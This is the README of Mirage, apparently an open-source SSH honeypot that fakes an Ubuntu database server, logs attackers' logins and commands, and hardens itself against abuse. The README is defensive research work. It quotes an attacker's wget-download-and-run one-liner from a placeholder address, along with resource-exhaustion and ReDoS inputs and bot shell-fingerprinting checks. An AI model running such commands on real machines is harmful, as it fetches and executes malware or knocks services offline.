# Mirage

**An SSH honeypot: a fake server that lets attackers in and writes down everything they do.**

After a few wrong passwords one works, as on a weak real server. The attacker gets a convincing Ubuntu
database server with files, processes, users
and a half-forgotten config with a database password. None of it exists: no command is ever executed,
nothing is ever downloaded, and every step lands in a log.

```
root@prod-db-01:~# cd /tmp && wget http://198.51.100.7/bot.sh; chmod +x bot.sh; ./bot.sh
Connecting to 198.51.100.7:80... connected.
HTTP request sent, awaiting response... 200 OK
...
‘bot.sh’ saved [106734/106734]
```

What we get from it:

```json
{"ts": "...", "session": "07b8...", "event": "login", "username": "root", "password": "hunter2"}
{"ts": "...", "session": "07b8...", "event": "download", "command": "wget", "url": "http://198.51.100.7/bot.sh"}
```

## Quick start

Requires Python 3.11+.

```bash
./start.sh                       # light mode, about 50 MB of memory
ssh root@localhost -p 2222       # in another terminal; the first 2-5 passwords fail on purpose

python tools/replay.py           # list of sessions
python tools/replay.py 07b8d8be  # everything one attacker did
python tools/dashboard.py        # two web pages with the statistics
```

## How it works

```
attacker ──SSH──▶ server.py      lets a login in after a few tries (auth.py), records address, client and password
                     │
                  shell.py       joins commands like bash: | && || ; > 2>&1 $(...)
                     ├─ parser.py     cuts the line into commands
                     ├─ commands/     92 commands answered by our own code
                     ├─ vfs.py        the fake disk, in memory, a new copy for every session
                     └─ llm.py        optional: a local model answers unknown commands
                     │
                  data/logs/*.jsonl
```

**One story.** All facts about the machine live in `machine.py`. `free`, `df`, `ps`, `/proc/meminfo` and the
welcome text read the same numbers, because a contradiction is how people recognise a honeypot.

**The LLM is optional.** The first version let a language model invent every answer. It was slow, needed several
GB of memory and contradicted itself: `mkdir` printed text, file counts changed. Now code answers everything it
can, and the model is only asked about commands the code does not know:

```bash
./start.sh ai     # uses Ollama with qwen2.5:7b, or any OpenAI-compatible API (see below)
```

## Dashboard

`tools/dashboard.py` turns the logs into two plain HTML files in `data/`: how far the visitors got, connections over
time, top user names, passwords, commands and download links.

| Page | What is in it |
|---|---|
| `dashboard-private.html` | everything, with addresses and the commands Mirage could not answer yet |
| `dashboard-public.html` | no addresses; a password or a command is shown only if 3 different addresses sent it |

`123456` comes from every bot's list, but a password seen from one address may be somebody's real one.

## Defending the honeypot itself

The attacker controls every character we read, so the honeypot is a target too.

| Attack | Defence |
|---|---|
| Use it as a proxy to attack others | port forwarding, sftp, scp and agent forwarding are refused |
| Make it download malware or ask a hostile DNS server | `wget`, `curl` and `ping` never touch the network |
| Freeze it with a regular expression (ReDoS) | `grep`, `sed` and `[[ =~ ]]` patterns never reach Python's `re`: an automaton follows every place of the pattern at once, with a step budget (`commands/text.py`); our own patterns are tested with hostile lines |
| Freeze it with a script that starts itself, or a long script started many times | 1000 steps, 6 levels, 40 nested blocks, 400,000 characters of script and 1 second of our time per line |
| Make one command do a lot (`find / / / ...`, `cat a a a ...`, `printf '%0999999999d'`, `sed 'p;p;p;...'`) | a command reads at most 400,000 characters, visits at most 20,000 paths and prints at most 400,000; one `sed` stops itself after 0.25 seconds |
| Fill the memory or the real disk | limits for files, variables, sessions, output and the daily log; a session's disk shares the big start disk and keeps only its changes |
| Attack the person who reads the log | `replay.py` prints escape codes as text; the dashboard escapes HTML, has no JavaScript and forbids the browser to run any |
| Break the log with a U+2028 character, which Python's `splitlines()` takes for a line end | the log is cut only at `\n` |
| Spot it with `busybox MIRAI` | answers `MIRAI: applet not found`, as a real busybox does |

## Bots that test whether the shell is real

On its first evening online one bot logged in 75 times, each time with a new password, and ran the same 13
checks. Mirage failed four of them and the bot left without running anything else:

| The bot checked | Real Linux | Mirage before | Now |
|---|---|---|---|
| `"$((260*359+67))"` | `93407` | printed the sum as text | counts like bash: 64-bit, C operators, `arithmetic.py` |
| `"$$"` in two new shells | two different pids | `48213` every time | every new process gets a higher pid |
| `set -- a b; echo "$#\|$1\|$2"` | `2\|a\|b` | `$#\|\|` | `$#`, `$1`, `$@`, `set --`, `shift`, `sh -c '...' a b` |
| `f() { ...; }; f value` | runs the function | "unknown script" | functions with their own `$1` |
| any password | one password works | every password worked | 2-5 tries fail first, then one works and stays the only one |

All 13 lines from the log now get the same answers as from real bash; the test is in `tests/test_shell.py`.

### The second wave (16 December)

Two days later that bot passed all 13 checks and went on to a second stage, and two other bots came.
They send errors to `/dev/null`, so the logs looked fine. The problems showed only when the logged commands
were run again and every answer was compared with real bash:

| What happened | Why | Now |
|---|---|---|
| A 1,100-character check ended in `syntax error: unexpected end of file` | the SSH library cuts typed lines at 1,024 characters by default | lines of up to 64 KB (`max_line_length` in `server.py`) |
| A bot counted files (`find / -maxdepth 4 -type f \| wc -l`), processes in `/proc`, connections in `/proc/net/tcp` | the fake disk had 151 files and `/proc` was empty | a disk built from the real Ubuntu 22.04 file lists (`packages.py`, `ubuntu_files.py`) and a `/proc` that agrees with `ps`, `ss` and `uptime` (`procfs.py`) |
| `grep -E '^[0-9]+$'` found nothing | the safe matcher knew only `.*` | `+ * ?` and `[[:digit:]]` on an automaton that stays linear in time |
| `[ -d /tmp ]` gave `command not found` | `test`, `[`, `[[`, `local` and `let` were never written | `commands/conditions.py`, answers checked against bash 5.1 |
| A bot that collects the CPU model and GPU (what miners do first) got empty answers | `sed` and `tr` printed nothing, `printf` knew only `%s` and `%d` | `commands/editors.py` and `commands/formatting.py`, checked against GNU sed, tr and bash |
| Its next script stopped in the middle | our own limit cut a command at 4,096 characters | 64 KB, with every budget measured on 64 KB attack lines |

## Running it in the cloud

`deploy/` puts the honeypot on a disposable Azure VM, in a resource group of its own:

```bash
az login && deploy/azure.sh      # about a minute, then port 22 of the new VM is the honeypot
deploy/logs.sh                   # copies the logs to data/cloud, lists the sessions, updates the dashboard
az group delete --name mirage    # removes everything
```

- The real SSH moves to port 22022: keys only, reachable only from your own address.
- The honeypot runs as a user with no shell, in a systemd sandbox, and cannot change its own code.
- It cannot open a connection to anyone. The VM itself may only download updates (ports 80 and 443).

## Tests

```bash
pip install -r requirements-dev.txt
pytest --cov=mirage
```

They include real SSH connections, 3000 random command lines, and attempts to hang or fill the server.

## Configuration

| Variable | Default | Meaning |
|---|---|---|
| `MIRAGE_HOST` | `127.0.0.1` | listen address (`0.0.0.0` = open to the network) |
| `MIRAGE_PORT` | `2222` | listen port |
| `MIRAGE_HOSTNAME` | `prod-db-01` | fake hostname |
| `MIRAGE_DATA_DIR` | `data` | logs and the host key |
| `MIRAGE_IDLE_TIMEOUT` | `300` | seconds before a silent session is closed |
| `MIRAGE_LOGIN_FAILS` | `2-5` | how many tries fail before one works, a random number in this range per address |
| `MIRAGE_LLM` | `0` | `1` = ask the LLM about unknown commands |
| `MIRAGE_LLM_URL` | Ollama on localhost | OpenAI-compatible `/chat/completions` URL |
| `MIRAGE_LLM_MODEL` | `qwen2.5:7b` | model name |
| `MIRAGE_LLM_API_KEY` | empty | API key, if the backend needs one |

## Known limits

- Here-documents (`<<EOF`, `<<<`) and arrays are not understood yet.
- `sed` knows `s`, `y`, `d`, `p`, `q`, `=`, `|` and line ranges; with `\1`, a repeated group or the hold space it prints nothing.
- `/proc` does not change during a session, and device files look like ordinary files.
- Interactive programs (`vim`, `top`, `mysql`) do not open.
- A "downloaded" file has a size but no contents, so reading it gives `Input/output error`.

## Roadmap

- [x] Fake SSH server, JSONL logs, replay tool
- [x] Fake disk and commands in code, optional LLM
- [x] Limits against abuse, tests
- [x] Dashboard: top passwords, commands and download links
- [x] Run it on an isolated cloud VM
- [ ] Write up what real attackers did

## Safety

Put the public version only on an isolated, disposable VM, never on a machine that holds anything you care about.
The logs contain IP addresses and passwords that people typed. Do not publish them as they are.

## License

[MIT](LICENSE)
